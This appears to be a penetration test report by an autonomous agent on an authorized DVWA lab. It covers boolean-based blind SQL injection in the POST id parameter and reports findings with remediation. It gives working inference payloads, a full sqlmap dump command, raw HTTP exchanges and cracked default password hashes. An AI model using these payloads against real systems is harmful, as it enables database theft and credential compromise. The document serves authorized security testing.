# Penetration Test Report — DVWA SQL Injection (Blind), Security: Medium

- Date: 2026-08-17
- Tester: ultron (autonomous offensive-security agent)
- Engagement slug: dvwa-sqli-blind-medium

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on XAMPP, http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: Vulnerability: SQL Injection (Blind) — /dvwa/vulnerabilities/sqli_blind/
- Security level: medium
- Authorization: owner-authorized lab engagement against the owner's own
  environment (Windows host [REDACTED_INTERNAL_IP] on VMware VMnet8; Kali guest
  [REDACTED_INTERNAL_IP]).
- Constraints honored: all attack traffic from Kali via mcp_kali_* through the
  Burp proxy ([REDACTED_INTERNAL_IP]:8080); screenshots via the rule-3a headless-browser
  exception (visual evidence only, host origin).

## 2. Summary

The SQL Injection (Blind) module at security level MEDIUM is exploitable via
boolean-based blind SQL injection in the POST `id` parameter. The medium-level
defence (mysql_real_escape_string) is ineffective because the parameter is
concatenated UNQUOTED into the query. A clean boolean oracle ("User ID exists"
vs "User ID is MISSING") allowed full extraction of the database: schema name
(dvwa), DBMS version (10.4.32-MariaDB), and the complete users table including
the admin password hash. All stored hashes are unsalted MD5 and were cracked
instantly, yielding plaintext credentials for every account.

- Outcome: FULL DATABASE COMPROMISE of the dvwa schema; plaintext credentials
  for all users (admin/password, smithy/password, 1337/charley, pablo/letmein).
- Overall severity: CRITICAL

| ID | Finding | Severity |
|----|---------|----------|
| F-001 | Boolean-based blind SQLi in POST `id` (unquoted numeric context) | High |
| F-002 | Full DB exfiltration via the blind oracle (credentials captured) | Critical |
| F-003 | Unsalted MD5 password storage | High |
| F-004 | Application connects to the database as root | High |

## 3. Step-by-step narrative

### Phase 0 — MCP pre-flight (owner directive 2026-08-17)
- mcp__kali__server_health: healthy, all essential tools available.
- Burp MCP reachable (get_proxy_http_history count=1 offset=0 OK).
- Proxy canary http://example.com/diag-canary-20260817 through 127.0.0.1:8080
  confirmed present in proxy history (get_proxy_http_history_regex).
- Kali->Burp chain verified: curl via [REDACTED_INTERNAL_IP]:8080 succeeded.

### Authentication & setup
- From Kali, through the Burp proxy: scraped `user_token` from login.php,
  POSTed admin/password (302 -> index.php), then scraped the security.php
  token and POSTed `security=medium` (302). Cookie jar: PHPSESSID +
  `security=medium`.

### Enumeration
- GET /dvwa/vulnerabilities/sqli_blind/ showed a POST form with
  `<select name="id">` (values 1-5) and submit button `Submit`; page footer
  confirmed "Security Level: medium", "SQLi DB: mysql".
- Baselines: id=1 -> "User ID exists in the database."; id=6 -> "User ID is
  MISSING from the database." — the boolean oracle.

### Vulnerability analysis & confirmation
- `id=1 AND 1=1` -> "exists" (injected TRUE)
- `id=1 AND 1=2` -> "MISSING" (injected FALSE)
- `id=1' AND '1'='1` -> oracle string absent (query error), confirming
  quote-escaping is in place and the parameter sits in an unquoted numeric
  context — so escaping is bypassed by quote-free numeric injection.
- Command shape (all from Kali via proxy [REDACTED_INTERNAL_IP]:8080):
  `curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_sqli.jar -X POST .../sqli_blind/ --data-urlencode "id=<PAYLOAD>" --data-urlencode "Submit=Submit"`

### Exploitation
- Manual quote-free extraction (ASCII/SUBSTRING inference; quotes are mangled
  by escaping, so byte arithmetic was used):
  - DATABASE() = dvwa (LENGTH=4; bytes 100,118,119,97)
  - @@version = 10.4.32-MariaDB (15 chars)
- Successful payloads, verbatim request parameters (all POST
  /dvwa/vulnerabilities/sqli_blind/, body `id=<payload>&Submit=Submit`,
  cookie `security=medium; PHPSESSID=...`; full HTTP request/response
  transcripts: [evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt)):
  - `id=1 AND 1=1`                         -> "User ID exists in the database."
  - `id=1 AND 1=2`                         -> "User ID is MISSING from the database."
  - `id=1 AND LENGTH(DATABASE())=4`        -> exists (DB name length = 4)
  - `id=1 AND ASCII(SUBSTRING(DATABASE(),1,1))=100` -> exists (char 1 = 'd')
  - `id=1 AND ASCII(SUBSTRING(DATABASE(),2,1))=118` -> exists (char 2 = 'v')
  - `id=1 AND ASCII(SUBSTRING(DATABASE(),3,1))=119` -> exists (char 3 = 'w')
  - `id=1 AND ASCII(SUBSTRING(DATABASE(),4,1))=97`  -> exists (char 4 = 'a')
  - `id=1 AND LENGTH(@@version)=15`        -> exists (version length = 15)
  - `id=1 AND ASCII(SUBSTRING(@@version,1,1))=49`   -> exists (char 1 = '1')
- Full dump via sqlmap (detached on Kali, proxied):
  `sqlmap -u "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/"
   --data="id=1&Submit=Submit"
   --cookie="PHPSESSID=...; security=medium"
   --proxy=http://[REDACTED_INTERNAL_IP]:8080 -p id --dbms=mysql --technique=B
   --batch --level=3 --risk=1 -D dvwa -T users --dump`
  -> dumped dvwa.users (5 rows): [evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)

Verbatim proving exchanges:

HTTP Request (TRUE condition)
```http
POST /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium

id=1+AND+1%3D1&Submit=Submit
```

HTTP Response (TRUE condition)
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8

...
<pre>User ID exists in the database.</pre>
```

HTTP Request (FALSE condition)
```http
POST /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium

id=1+AND+1%3D2&Submit=Submit
```

HTTP Response (FALSE condition)
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8

...
<pre>User ID is MISSING from the database.</pre>
```

Why these exchanges prove the finding:
- the dropdown restriction was bypassed by modifying the POST body directly
- the value is still treated as executable SQL in an unquoted numeric context
- the visible TRUE/FALSE split proves the injected logic reached the query

### Post-exploitation
- Hash identification + cracking (Kali, hashlib vs small wordlist):
  - 5f4dcc3b5aa765d61d8327deb882cf99 = MD5('password') (admin, smithy)
  - 8d3533d75ae2c3966d7e0d4fcc69216b = MD5('charley') (1337)
  - 0d107d09f5bbe40cade3de5c71e9e9b7 = MD5('letmein') (pablo)

## 4. Vulnerabilities found

### F-001 — Boolean-based blind SQLi in `id` (HIGH)
POST parameter `id` is escaped with mysql_real_escape_string but concatenated
unquoted into `SELECT ... WHERE user_id = $id`; escaping quotes gives no
protection in a numeric context. Boolean oracle: "exists" vs "MISSING".
Full evidence, reproduction guide and screenshots: findings.md F-001.

Vulnerable code:

```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $id = $_POST[ 'id' ];
    $id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $id );
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
}
```

Why it is vulnerable:
Escaping does not help here because the value is injected into an UNQUOTED
numeric SQL context. Quote-free payloads like `1 AND 1=2` still execute as SQL,
and the application's `exists`/`MISSING` response pair becomes a boolean oracle.

File/path reference:
`D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\medium.php` (lines 3-15, 45-50)

![form](evidence/2026-08-17_F-001_form.png)
![FALSE payload](evidence/2026-08-17_F-001_payload_false.png)
![FALSE oracle](evidence/2026-08-17_F-001_result_false.png)
![TRUE payload](evidence/2026-08-17_F-001_payload_true.png)
![TRUE oracle](evidence/2026-08-17_F-001_result_true.png)

### F-002 — Full database exfiltration (CRITICAL)
The oracle was used to extract DATABASE()=dvwa, @@version=10.4.32-MariaDB and
the entire dvwa.users table (credentials incl. admin). Dump:
[evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)

Vulnerable code:

```php
$query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

```php
$_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
```

Why it is vulnerable:
The exfiltration works because the medium-level sink still evaluates the
attacker-controlled `id` expression as SQL. Its impact is amplified because the
application connects as `root`, so the oracle is not constrained to a narrow
least-privilege schema view.

File/path reference:
`D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\medium.php` (line 13); `D:\xampp\htdocs\dvwa\config\config.inc.php` (line 20)

### F-003 — Unsalted MD5 password storage (HIGH)
All hashes cracked instantly (password/password, charley, letmein).

Vulnerable code:

```php
$pass = $_POST[ 'password' ];
...
$pass = md5( $pass );
...
$query  = "SELECT * FROM `users` WHERE user='$user' AND password='$pass';";
```

```php
$create_tb = "CREATE TABLE users (user_id int(6), ..., password varchar(32), ...)";
$insert = "INSERT INTO users VALUES
    ('1','admin','admin','admin',MD5('password'), ...),
    ...
    ('5','Bob','Smith','smithy',MD5('password'), ...);";
```

Why it is vulnerable:
DVWA hashes passwords with unsalted MD5 and stores them in a 32-character
column. Those hashes are fast to brute-force and trivially recoverable once the
table is exposed.

File/path reference:
`D:\xampp\htdocs\dvwa\login.php` (lines 24-27, 39-40); `D:\xampp\htdocs\dvwa\dvwa\includes\DBMS\MySQL.php` (lines 42-59)

### F-004 — Application connects to the database as root (HIGH)
CURRENT_USER() = `[REDACTED_DB_HOST_CONTEXT]`, extracted MANUALLY (no sqlmap) via
binary-search boolean inference — 120 requests using payloads of the form
`id=1 AND ORD(MID(IFNULL(CAST(CURRENT_USER() AS CHAR),0x20),<pos>,1))><mid>`.
Any SQLi here executes with DB superuser rights (all schemas; likely FILE
privilege -> host file read / web-shell write). Remediation: dedicated
least-privilege DB account.

Vulnerable code:

```php
# If you are using MariaDB then you cannot use root, you must use create a dedicated DVWA user.
$_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
$_DVWA[ 'db_password' ] = getenv('DB_PASSWORD') ?: '';
```

Why it is vulnerable:
Despite the warning comment, DVWA defaults the live application DB user to
`root`. Any successful SQL injection therefore inherits superuser privileges.

File/path reference:
`D:\xampp\htdocs\dvwa\config\config.inc.php` (lines 15-21)

Note: the manual binary-search technique (reverse-engineered from sqlmap's
own proxied traffic and verified live — admin MD5 re-extracted in 264
requests) is now codified in the ultron skill `manual-blind-sqli` with a
reusable script (skills/manual-blind-sqli/).

## 5. Objective / outcome

There is no literal flag file in this lab module; the engagement objective —
compromise of the backend data store via the blind SQLi — was achieved:

- Database: dvwa @ 10.4.32-MariaDB
- dvwa.users fully dumped; plaintext credentials recovered:
  - admin : password
  - smithy : password
  - 1337 : charley
  - pablo : letmein

## 6. Evidence index

- [findings.md](findings.md)
- [evidence/2026-08-17_F-001_form.png](evidence/2026-08-17_F-001_form.png)
- [evidence/2026-08-17_F-001_payload_false.png](evidence/2026-08-17_F-001_payload_false.png)
- [evidence/2026-08-17_F-001_result_false.png](evidence/2026-08-17_F-001_result_false.png)
- [evidence/2026-08-17_F-001_payload_true.png](evidence/2026-08-17_F-001_payload_true.png)
- [evidence/2026-08-17_F-001_result_true.png](evidence/2026-08-17_F-001_result_true.png)
- [evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt)
- [evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)

## 7. Remediation

1. F-001/F-002 (root cause): replace dynamic SQL with prepared statements
   (PDO/mysqli) for every query; bind `id` as an integer. Never concatenate
   client input; do not rely on escaping for numeric contexts. Enforce
   server-side integer validation (the <select> whitelist is client-side only
   and trivially bypassed, as demonstrated).
2. F-002 (defence in depth): run the web app with a least-privilege DB account;
   add detection/alerting for inference traffic (hundreds of near-identical
   boolean-probing POSTs per minute are trivially detectable).
3. F-003: migrate password storage to password_hash() (bcrypt/argon2id) with
   per-user salts; force password resets.

## 8. Conclusion

The medium-level blind SQL injection path remains fully exploitable despite the
attempted escaping defense. Because the input stays in an unquoted numeric SQL
context, the application still evaluates attacker-supplied boolean logic and
exposes a clean oracle for database extraction.

## 9. Evidence index

- findings.md — full structured findings log (write-as-you-go)
- evidence/2026-08-17_F-001_form.png — vulnerable form (medium)
- evidence/2026-08-17_F-001_payload_false.png — FALSE payload staged
- evidence/2026-08-17_F-001_result_false.png — "MISSING" oracle
- evidence/2026-08-17_F-001_payload_true.png — TRUE payload staged
- evidence/2026-08-17_F-001_result_true.png — "exists" oracle
- evidence/sqlmap_users_dump.csv — full dvwa.users dump
- evidence/successful_payloads_http.txt — verbatim HTTP request+response
  transcripts for every successful payload (F-001 oracle confirmations and
  F-002 extraction payloads)
- Burp proxy history — complete request/response transcripts of all Kali-side
  attack traffic (login, security-level change, oracle probes, sqlmap run).
